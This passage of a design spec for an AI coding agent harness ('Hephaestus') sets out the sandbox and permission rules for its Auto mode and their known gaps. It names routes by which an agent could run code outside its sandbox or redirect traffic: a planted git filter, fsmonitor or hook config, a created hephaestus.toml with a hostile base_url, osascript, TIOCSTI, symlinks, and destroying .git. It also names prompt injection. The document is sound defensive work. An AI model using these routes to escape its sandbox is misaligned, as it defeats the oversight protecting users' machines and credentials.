   **No cheap fix keeps Q1's "commit works".** Each file is ordinary writable git state
   (`index` must be writable to commit), and bwrap cannot match a path pattern. So these are
   **measured caveats**, consistent with Q5's stance. What blunts them: the harness's own git
   calls are hardened and ignore all of this (§10.1: explicit `GIT_DIR`/`GIT_COMMON_DIR`,
   `core.hooksPath=/dev/null`, `core.fsmonitor=`). Code that runs *inside* the sandbox has no
   network. The trigger to revisit is codex's whole-`.git` shape (§11).
5. **macOS IPC the profile allows.** `(allow default)` permits Mach IPC. `launchctl submit` is
   refused [measured], and `defaults write` is now refused by `(deny user-preference-write)`
   [measured, §5.4]. Apple Events (`osascript … tell application "Terminal" to do script`) and
   LaunchServices (`open`) could still ask an unconfined process to act [**unmeasured** — running
   them pops system dialogs, so the plan's hand-check H8 measures them with the maintainer present;
   if either reaches an unconfined process, the maintainer decides between `(deny appleevent-send)` /
   a LaunchServices rule and shipping with the caveat shown].
6. **TIOCSTI terminal injection.** Closed in Auto by `(deny file-ioctl (literal "/dev/tty"))` on
   macOS and `--new-session` on Linux [reviewer-measured; not reproduced in this revision's
   tty-less probe — §5.4]. If a real-tty probe shows either does not hold, this becomes a measured
   caveat.
7. **Linux path-bound Unix sockets outside `/run`** (§5.3): a socket under `/tmp` or another bound
   path stays reachable [measured]. `/run` daemon sockets (docker, systemd user bus) and abstract
   sockets are closed by `--tmpfs /run` + `--unshare-net` [measured].
8. **Hard links** out of a writable root (`Caveat::HardLinkTraversal`, both backends, as today).
   [measured, unchanged.]
9. **Prompt injection itself.** Auto runs whatever an injected instruction says, inside the box.
   The box is the whole defense. A reviewer model is the next layer (§11).
10. **Config files in subdirectories.** Only `<cwd>/hephaestus.toml` and `<cwd>/.mcp.json` are
    carved out. Copies planted in a subdirectory are read only if the user later starts
    Hephaestus from that subdirectory (§7.1). [verified from the loader's `./` paths]
11. **Linux: an absent `hephaestus.toml` or `.mcp.json` can be created** [measured, Revision 3].
    bwrap can protect only a path that exists, and every way of mounting over an absent path
    leaves a file or directory on the host (§7.1). For `.mcp.json`, fingerprint pinning is the
    defense (a planted server is `Ask`ed before it is ever spawned). **For `hephaestus.toml` there
    is none on Linux.** A created file with a hostile `base_url` redirects the next daemon's
    traffic (conversations, plus `HEPH_OPENAI_API_KEY` for the default profile). macOS closes this
    (measured). The trigger to revisit is a bwrap feature or a Landlock layer that can deny
    creation without a mountpoint. *(Closure, 2026-09-25: the same limit applies to an absent
    `.git/commondir` and `.git/config.worktree`, carved out by review 1.)*
12. **Linux: a symlinked protected name can be replaced** [reviewer-measured, review 1]. If
    `.mcp.json` (say) is a symlink, bwrap protects the target, and only when the target is inside
    the roots. The link itself can be removed and recreated. Binding the link name instead made
    bwrap refuse to start for an absolute symlink, which broke Auto outright. macOS protects the
    name with a literal deny (write, `rm` and recreate all fail). A test records the Linux gap.

### 10.1 Harness-side git config code-execution — blocker, fixed as Task 0

**The hole.** Every turn, `crates/server/src/dispatch.rs` runs `hephaestus_vcs::capture` twice
(`Baseline` at submit ~:4446, `Head` at finish ~:4862) **host-side, unconfined, with network**. It
runs `git add -A` with a temp index (`crates/vcs/src/snapshot.rs`) under only
`GIT_CONFIG_PARAMETERS='core.quotepath=false' 'diff.external=' 'core.pager=cat'`
(`crates/vcs/src/git.rs` ~:308, `apply_environment`). `write`/`edit` are Allow and unsandboxed in
**both** Ask and Auto, so the model can plant repo config unasked in either mode — **this is a
pre-existing hole in Ask, not new to Auto**, and Task 0 ships even if Auto slips.

**Measured** (git 2.50.1, reproducing the exact temp-index + scrub set `crates/vcs` uses):

- a planted `.git/config` `[filter "x"] clean = <cmd>` plus in-tree `.gitattributes` `* filter=x`
  **executed `<cmd>` host-side** on the next `git add -A` (FILTER_RAN, three times — once per staged
  path);
- a planted `.git/config` `core.fsmonitor = <cmd>` **executed `<cmd>` host-side** on the same
  invocation (FSMONITOR_RAN).

**Neutralization, as implemented by the Task 0 rework** (every point below was measured by the
round-2 reviewer against the exact `crates/vcs` invocation shape):

- **Every override goes through `GIT_CONFIG_COUNT` / `GIT_CONFIG_KEY_<n>` /
  `GIT_CONFIG_VALUE_<n>`**, including the three existing ones. That scheme has no quoting to
  get wrong. The old `GIT_CONFIG_PARAMETERS` single-quote scheme was **bypassed** by a driver
  whose name contains `=`: the blank for it parsed as a different key, and the driver ran.
- **`core.fsmonitor=`** (blank), always. It defeats the fsmonitor hook [measured].
- **Filter drivers are enumerated, per capture.** Git has no wildcard for them.
  `core.attributesFile=/dev/null` + `GIT_ATTR_NOSYSTEM=1` do **not** cover an in-tree
  `.gitattributes` [measured: the filter still ran].
  - **Enumerate:** `git config --name-only -z --get-regexp '^filter\.'`. NUL-separated names
    parse unambiguously even with `=`, spaces or newlines in them. The driver name is what lies
    between `filter.` and the last `.`.
  - **Override each driver:** `filter.<name>.clean=`, `filter.<name>.smudge=` and
    `filter.<name>.process=` blank, plus **`filter.<name>.required=false`**. Without that last
    one, git-lfs's `required = true` turns the blanked driver into a hard failure: `git add`
    exited 128 and the capture failed. The cost is accepted and stated: an LFS-tracked file is
    snapshotted as its full working-tree blob, not as a pointer.
  - **When:** lazily, inside `capture`, never in `Git::new`. `Git::new` stays IO-free, and a
    `Git` built earlier cannot carry a stale driver list.
- **Explicit `GIT_DIR`, `GIT_COMMON_DIR` and `GIT_WORK_TREE`** when `<root>/.git` is a directory.
  This makes git ignore a `.git/commondir` planted *between* enumeration and use. That race won
  **16 of 60** runs before and **0 of 60** after.
- **`core.hooksPath=/dev/null` is load-bearing**, not belt-and-braces. `commit-tree` runs no
  hooks, but **`update-ref` runs the `reference-transaction` hook** [measured: a planted
  `.git/hooks/reference-transaction` ran on the snapshot's `update-ref` without it]. Revision 2's
  "snapshots use `commit-tree`, which runs no hooks" was the wrong argument and is struck.
- **Belt-and-braces keys** for the subcommands `crates/vcs` runs in production (`rev-parse`,
  `config`, `add`, `write-tree`, `commit-tree`, `update-ref`, `diff`, `diff-tree`):
  `core.sshCommand=`, `credential.helper=`, `core.editor=`, `core.askPass=`. `diff.external=` is
  already set, and `render.rs`/`manifest.rs` already pass `--no-ext-diff --no-textconv`.
  `apply --check` is **not** on the production list: only render.rs's tests run it.
  `commit.gpgSign` does not matter, because `commit-tree` does not consult it [reviewer-measured].

**Residual race sources, stated rather than claimed closed.** Enumeration and use are two git
invocations, so a driver *name* that first appears between them escapes the blanks. Explicit
`GIT_DIR`/`GIT_COMMON_DIR` close the `commondir` route. Three routes stay open:
- a config file named by an `[include]`/`[includeIf]` whose target is writable;
- `.git/config.worktree`, when `extensions.worktreeConfig` is on;
- `.git` being a **file**. Explicit `GIT_DIR` is set only for a directory, so the gitdir pointer
  is re-read on each invocation.

Each needs a concurrent writer inside the window. In Auto that writer is a sandboxed command
running at the same moment as the capture. In Ask it is the model's own `write` tool, which
Task 0b's protected list (§10.5) narrows. An include target *outside* the project is also caught
by Task 0b's containment rule.

*Closure (2026-09-25, implementation review 1, item 4).* The first route is narrowed: a capture
refuses any repo whose **local** config has `[include]`/`[includeIf]` (such repos lose the per-turn
diff view). The repo is resolved once by a clean `rev-parse` (inherited `GIT_*` removed; the
toplevel must be the root or its ancestor, which rejects `core.worktree` redirects), and the three
paths are pinned from its answer. Pinning `GIT_DIR` now covers a `.git` file too, so the third route
applies only to that first `rev-parse`. The Head capture is skipped when the Baseline found no
repository, so a repo the model creates mid-turn is never captured.

**Task 0** (plan) implements this in `crates/vcs/src/git.rs` (`apply_environment`, the one env
choke point, plus the lazy enumeration in `capture`). It adds probe tests to `crates/vcs`'s own
suite proving that none of the following runs on the next snapshot: a planted filter, fsmonitor,
`=`-named driver, planted `commondir`, or `reference-transaction` hook. A `required` LFS driver
still captures. This lands early and independently of Auto.

### 10.5 File-tool containment + protected paths: `write`/`edit` Ask outside the project, in every mode

**Ruled (maintainer, 2026-09-24, §12 Q6). Plan Task 0b.** `write` and `edit` run in-process and
unsandboxed in every mode (§1). From Task 0b on, a call to either of them is `Ask` when its
target is **outside the project** or **on the protected list**. Otherwise it is `Allow`, as today.
This holds in every mode. In Plan both tools are already `Deny`, and that is unchanged.

**Precedent.**
- codex auto-approves `apply_patch` only when every path in the patch is writable under the
  same filesystem policy its shell sandbox uses (`can_write_path_with_cwd`). Otherwise it asks,
  or rejects with *"writing outside of the project"* (`codex-rs/core/src/safety.rs:14`, `:60`,
  `:121`).
- claude-code's `acceptEdits` auto-accepts edits inside the working directory only. Its
  changelog fixes a symlinked-parent escape from that directory (`CHANGELOG.md:4043`) and a
  symlink swapped after the check (`:10`). It also asks before writing config files that grant
  code execution, even inside the directory (`:1920`). The protected list below is the same idea.

**1. "The project" is the bash sandbox's writable roots, built by the same function.** Those
roots are the session cwd and `std::env::temp_dir()`, as `SandboxedExec::new` builds them today
(`crates/core/src/sandboxed.rs`). Task 7's per-mode policies keep the same roots (plan A3).
Task 0b moves that two-element list into one `core` function. `SandboxedExec::new`, Task 7's
`session_sandbox_policy` and the file-tool check all call it, and each passes the result to
`SandboxPolicy::new`. So both envelopes use the same list and the same canonicalization, and a
test pins them equal.
- **The temp dir does not ask.** In Auto a sandboxed `bash` writes there unasked, so asking
  the write tool there would protect nothing. codex's `workspace_write` also makes `$TMPDIR` and
  `/tmp` writable (`codex-rs/protocol/src/permissions.rs:766-778`), so its `apply_patch`
  auto-approves there. Neither Hephaestus nor a login shell runs anything from the temp dir.
  claude-code has no such exception, and we differ on purpose: this rule targets persistence
  and code-execution files, and the temp dir holds none.
- **`/tmp` on macOS asks.** There `temp_dir()` is the per-user `$TMPDIR` under `/var/folders`,
  and `/tmp` → `/private/tmp` is not a root. The sandbox denies `/tmp` there too. On Linux
  `temp_dir()` is usually `/tmp`, so it is allowed on both sides.
- **Not the repository root.** A session started in a subdirectory of a repo does not reach
  the repo root. `../.git/config` is outside the project, so it asks. This matches the sandbox,
  which cannot write there either.

**2. Canonicalization: Revision 3's mechanism, run through the sandbox crate.** The target is
derived exactly as the tool derives it: `tools::path::resolve(cwd, path)`, lexical (`write.rs`
~:104, `edit.rs` ~:194). Then:
- **The longest existing ancestor is canonicalized** and the missing lexical tail is appended
  back.
  - An existing target is resolved through a symlink, because `write_file_atomic` writes
    through it (`ops/local.rs` ~:53).
  - A new file under a symlinked directory resolves to wherever the kernel will create it.
  - A *dangling* symlink is judged at the link itself, because the tool renames over it and
    does not write through it (~:56).
- **Each canonicalize is `SandboxPolicy::new([candidate])`**, the sandbox crate's own
  `std::fs::canonicalize`. `core`'s production code names no `std::fs` today [verified: every hit
  is test code], and this keeps it that way. `NotFound` walks up one component. Any other error
  is `Ask`, which fails closed. `/` always resolves.

**3. Two comparisons, both biased toward `Ask`.**
- **Containment is case-SENSITIVE** and compares component by component against the canonical
  roots. A case mismatch can only make a path look *outside* (an extra Ask). A case-insensitive
  containment test would treat `/w/PROJ/x` as inside `/w/proj` on Linux, where they are different
  directories.
- **The protected list is case-INSENSITIVE**, as in Revision 3: `.GIT/CONFIG` on APFS is
  `.git/config`. Matching more names can only add Asks.

**4. The protected list, inside the project.** It is relative to the canonical cwd and
unchanged from Revision 3:
- `.git/config`
- `.git/hooks/**`
- `.git/commondir`
- `.git/config.worktree`
- `.git` itself when it is a **file** (a gitdir pointer), or when the target *is* `<cwd>/.git`
- `hephaestus.toml`
- `.mcp.json`

`.gitattributes` is **not** on the list. It is a legitimate in-tree file that gets edited in
ordinary work, and §10.1's harness hardening already neutralizes the filter it would enable.
The list closes the **write-tool half** of the §7.1 / §10.1 / §10.4 vectors. The sandbox
carve-out closes the bash half, in Auto only. The containment rule closes everything outside the
project.

**5. Which tools.** Only `write` and `edit`.
- `memory` writes a fixed target and takes no path from the model (memory.md §4.6). §10 item 2
  states its one reach beyond a nested cwd.
- `todo` writes only the log.
- `task`'s child calls pass the same gate.
- `mcp_*` already asks unless pinned.
- `bash` is sandboxed.
- `MUTATING_TOOLS` is unchanged.

**6. Where the decision lives: inside `AllowlistPolicy::decide`, the innermost layer.** The
ruled stack `NoAsk → ModePolicy → PinningPolicy → AllowlistPolicy` (permission-modes-plan.md
GC 16, pinned by its order test) does not change. Each layer then does this:
- `PinningPolicy` passes the call through; it only acts on MCP calls.
- `ModePolicy` in **Ask** is the identity, so the answer is `Ask`.
- In **Auto** the answer is also `Ask`. The one widened cell (Ruling A0) is `bash` only, so
  A2's count of widened cells stays 1.
- In **Plan** the answer is `Deny`. Rule (a) returns `Deny` for `write`/`edit` whatever the
  inner decision was, so Plan never asks.
- `NoAsk` turns a child's `Ask` into `Deny` and carries the summary.
- A `PreToolUse` hook can only narrow further.

It is not a new decorator for two reasons. A fifth layer would re-rule GC 16. And `ModePolicy`
must stay pure (GC 15), while this check does IO. That IO is a read-only stat walk on the gate's
thread. It never runs speculatively: `step.rs` ~:320 tests `speculation_safe`, which admits only
`read`/`grep`/`glob`, *before* it calls `decide`.

**7. What the human is asked** (verbatim; `{…}` are display paths):
- outside: `"{tool} to {path} is outside the project{resolves}: file tools write without asking only inside {cwd} and the temp directory"`,
  where `{resolves}` is ` (it resolves to {canonical})` when a symlink moved it, and empty
  otherwise;
- protected: `"{tool} to {rel} is a protected path: it can make git or hephaestus run code or change where requests go, so it asks in every mode"`;
- unresolvable: `"{tool} to {path}: cannot resolve the path to check that it is inside the project ({detail})"`.

**What this is not.** It is a policy check and not an OS boundary. §10 item 2 names the
check-then-use race and the dotfiles-inside-the-project case. It adds **zero** wire or schema
cost: no new enum arm, no new parameter, and no change to `Policy` (plan Task 0b).

---

## 11. Refused and deferred

| Item | Status | Trigger |
|---|---|---|
| **Model-classifier reviewer** (claude-code `auto`, codex Guardian, openclaw auto-reviewer) | Deferred — a layer on top of Auto | Auto is shipped and measured, and a session shows the box alone is not enough (e.g. an IPC escape from §10.4–5 confirmed) |
| **Escape hatch** (run with network / unsandboxed after approval) | Deferred | Hand-check H4 fails, or the maintainer reports switching modes for the network more than a few times a day. Shape: codex's in-sandbox `network.enabled` request, not unsandboxed |
| **Per-host network allowlist** (proxy) | Deferred | Same as above, for package registries |
| **Denial footer / classifier** | Deferred | Hand-check H4 fails |
| **Network toggle inside Auto** | **Refused** | — (it is unasked + network, §5.2) |
| **`Bypass`** | Still refused | permission-modes.md Refusal 2's trigger, unchanged |
| **CLI `--permission-mode` / config default** | **In scope (ratified §12 Q2)** | plan Task 13 |
| **Harness git config hardening** | **In scope (Task 0)** | ships even if Auto slips (§10.1) |
| **`write`/`edit` Ask outside the project and on the §10.5 protected list, in every mode** | **In scope (Task 0b, ratified §12 Q6)** | closes the write-tool half of §7.1/§10.1/§10.4, and `hooks.json`/dotfile writes outside the project |
| **Check-then-use-proof file tools** (re-resolve at open time: an `openat` walk with `O_NOFOLLOW` from the canonical root, in `tools`) | Deferred (§10 item 2) | the race is reproduced (a same-batch `bash` plants a symlink that a `write` follows), or before any file tool gains an unasked path outside the project |
| **OS-confining `write`/`edit`** (running them in the sandbox, as codex runs `apply_patch`) | Deferred | the policy check is shown to be bypassable in a way re-resolving at open time cannot fix |
| **Per-call enforcement label in the log** | Deferred | `confine` can return different labels within one mode |
| **Detached child inherits parent mode** | Not this item | concurrent-turns.md's named gap |
| **TUI per-card tag** | Deferred | a TUI user asks which commands ran unasked |
| **Linux `/run` hiding (`--tmpfs /run`)** | **In scope (ratified §12 Q3)** | narrows `UnixSocketsReachable` (§5.3) |
| **Protecting `.git/commondir`/nested repos/rest of `.git`, and history** | **Refused for now (ratified §12 Q5)** / caveat | reverses Q1 "commit works"; shown as §10.4 caveat. Trigger: a real loss of local history or a host-side plant observed in use, which reopens codex's whole-`.git` shape |
| **Linux: absent `hephaestus.toml`/`.mcp.json` creatable** | Caveat (§10 item 11) | a bwrap/Landlock mechanism that denies creation without leaving a host mountpoint |
| **`(deny appleevent-send)` / LaunchServices rule (macOS)** | Deferred | hand-check H8 shows osascript/open reach an unconfined process |
| **Startup notice when a client attaches, with no flag, to a daemon already in Auto** | Deferred (closure, 2026-09-25) | needs a protocol change (the client cannot see the daemon default today) |
| **bwrap probe argv carrying Auto's exact flags** | Open nit (closure) | a host where the bare probe passes but `--unshare-net`/`--tmpfs /run`/`--new-session` fail |
| **Linux: protect absent `commondir`/`config.worktree` and symlinked names** | Caveat (§10 items 4, 11, 12) | same trigger as item 11 |

---

## 12. Open questions for the maintainer — RATIFIED 2026-09-23 (Q1–Q4), 2026-09-24 (Q5, Q6)

All six are now decisions. Kept here as the record.

1. **`.git` in Auto (Ruling A4) — RATIFIED.** Protect only `.git/hooks`, `.git/config` and the
   `.git` path literal; keep the rest writable so `git commit` works in Auto. (Not "all of `.git`
   read-only".) Plan Task 2 ships with this shape; §7 has the measurements and the `commondir`
   residual caveat.
2. **A way to start in Auto — RATIFIED: YES.** `--permission-mode auto` on the CLI **and** a
   `[permission] default_mode` key in `hephaestus.toml`. Refused (clear error, non-zero exit) on a
   non-enforcing host. Plan Task 13; §8.5.
3. **Linux Unix sockets — RATIFIED: add `--tmpfs /run` in Auto.** It closes the dangerous daemon
   sockets and abstract sockets (measured); `Caveat::UnixSocketsReachable` is narrowed to path-bound
   sockets outside `/run`, still shown. §5.3.
4. **macOS loopback cost — RATIFIED: accept it.** Auto blocks test suites that open a localhost
   socket to themselves (this repo's gateway tests among them); the alternative (allow loopback)
   reopens the proxy/daemon route §5.1 measured, so the cost is accepted. §5.1, §5.2.
5. **Git history in Auto — RATIFIED 2026-09-24: destructible, accepted.** Following
   claude-code's precedent, `.git` stays writable except hooks/config (and the `.git` literal
   against rename). `rm -rf .git` destroys local history and Hephaestus's own turn baselines
   (measured, both backends, §7). The spec, the tooltip and the prelude say so plainly: *pushed
   work is safe; local history is not protected.*
6. **`write`/`edit` outside the project — RATIFIED 2026-09-24: Ask, in every mode.** The file
   tools ask for any target outside the project, which means outside the bash sandbox's writable
   roots (cwd + temp dir, one shared derivation). They also ask for the §10.5 protected list
   inside the project. This holds in Ask and Auto, and Plan already refuses them. Precedent:
   codex `apply_patch` (`safety.rs:60`), claude-code `acceptEdits` (`CHANGELOG.md:4043`, `:1920`).
   Plan Task 0b; §10.5.

---

## 13. Amendments this spec requires

Each lands in the commit that makes it true (permission-modes-plan.md Global Constraint 10).

*Closure (2026-09-25, plan Task 11).* The doc amendments below are applied. `mode.rs` and
`git.rs` were amended by their own tasks. **Three code-doc amendments are still owed**, because
the closure pass was docs-only: `crates/tools/src/path.rs` (name `core::containment`),
`crates/sandbox/src/seatbelt.rs` `PROFILE_PREAMBLE` (it still says rule order does not matter),
and the `auto_edit_would_be_a_no_op` doc in `crates/core/src/policy.rs`. `vcs-crate.md` does not
exist; diffs.md §2.7 carries that text.

- **permission-modes.md** §3.1: a dated note under Refusal 1 and Refusal 2 pointing here —
  neither refusal is repealed; narrow-only is repealed for one cell (Ruling A0). The
  `PermissionMode` doc in `crates/events/src/mode.rs` changes the same way.
- **permission-modes.md** §5.4: `MODE_PRELUDE_ASK`'s new text.
- **sandbox-crate.md** §3.4 and §5.4: `Network` gains `Denied`; the label's network clause becomes
  a fact read from the enforcement, not a constant.
- **sandbox-linux.md** §3.5: the `--unshare-net` row — emitted when `Network::Denied`, and why it no
  longer makes the label false.
- **`crates/sandbox/src/seatbelt.rs`** `PROFILE_PREAMBLE` doc: rule order **does** matter for nested
  `subpath`/`literal` rules (§1, measured); and the preamble gains the Auto-only
  `(deny user-preference-write)` / `(deny file-ioctl (literal "/dev/tty"))` clauses (§5.4).
- **`crates/vcs/src/git.rs`** `apply_environment` doc: the hardening set (`GIT_CONFIG_COUNT`
  overrides, `core.fsmonitor=`, enumerated filter-driver blanks + `required=false`, load-bearing
  `core.hooksPath=/dev/null`, explicit `GIT_DIR`/`GIT_COMMON_DIR`/`GIT_WORK_TREE`) and *why* —
  the §10.1 blocker and its residual race sources.
  Amend the "Why `GIT_CONFIG_NOSYSTEM` is not set" reasoning to note the exec-key neutralization is
  now explicit rather than relying on the scrub set alone. (Task 0.)
- **vcs-crate.md / diffs.md §2.7**: the git-invocation environment now neutralizes config-driven
  code execution, with the measured vector and the enumerated-filter mechanism.
- **cli-crate.md** and **permission-modes.md**: `--permission-mode auto` + `[permission]
  default_mode`, and the refusal on a non-enforcing host (§8.5, Task 13).
- **permission-modes.md** §4: the `write`/`edit` containment + protected-list = `Ask`-in-every-mode
  rule (§10.5, Task 0b, ratified §12 Q6). **§3.1 Refusal 1** needs a dated note: its first ground,
  *"`AllowlistPolicy::v1()` already returns `Allow` unconditionally for `write` and `edit`"*, now
  holds only inside the project. The refusal still stands: an `acceptEdits`-style arm would ask in
  the same outside/protected cells (claude-code `CHANGELOG.md:4043`, `:1920`), so it still changes
  zero decisions. The doc of the `auto_edit_would_be_a_no_op` test changes the same way (Task 0b).
  **CLAUDE.md's** permission-modes paragraph repeats that ground and gets the same correction.
- **`crates/tools/src/path.rs`** module doc: *"`core` is the one crate that compares a resolved path
  against its roots"* now names its implementer (`core::containment`, Task 0b); `resolve` stays
  lexical.
- **diffs.md**: `turn/diff` for earlier turns fails after a sandboxed `rm -rf .git` in Auto
  (the baselines live in `refs/hephaestus/turns/*`), an accepted consequence of Q5 (§7).
- **events-crate.md** §8.2 ledger and the `SCHEMA_VERSION` / `PROTOCOL_VERSION` doc comments, **plus
  the historical delta pins**: `crates/events/src/surface.rs` (~:1058) and
  `crates/events/src/hooks.rs` (~:411) extend `before + 1 + 1 + 1 → + 1` more;
  `crates/protocol/src/lib.rs` (~:547) extends `before + 1 → + 1` more (plan Task 4).
- **docs/experiments/README.md**: the Permission modes row gains an Auto line — hypothesis "Auto
  cuts approval prompts to ~zero for off-allowlist shell commands with no escape measured in the
  hand-check"; default on failure is **removal of the arm**.
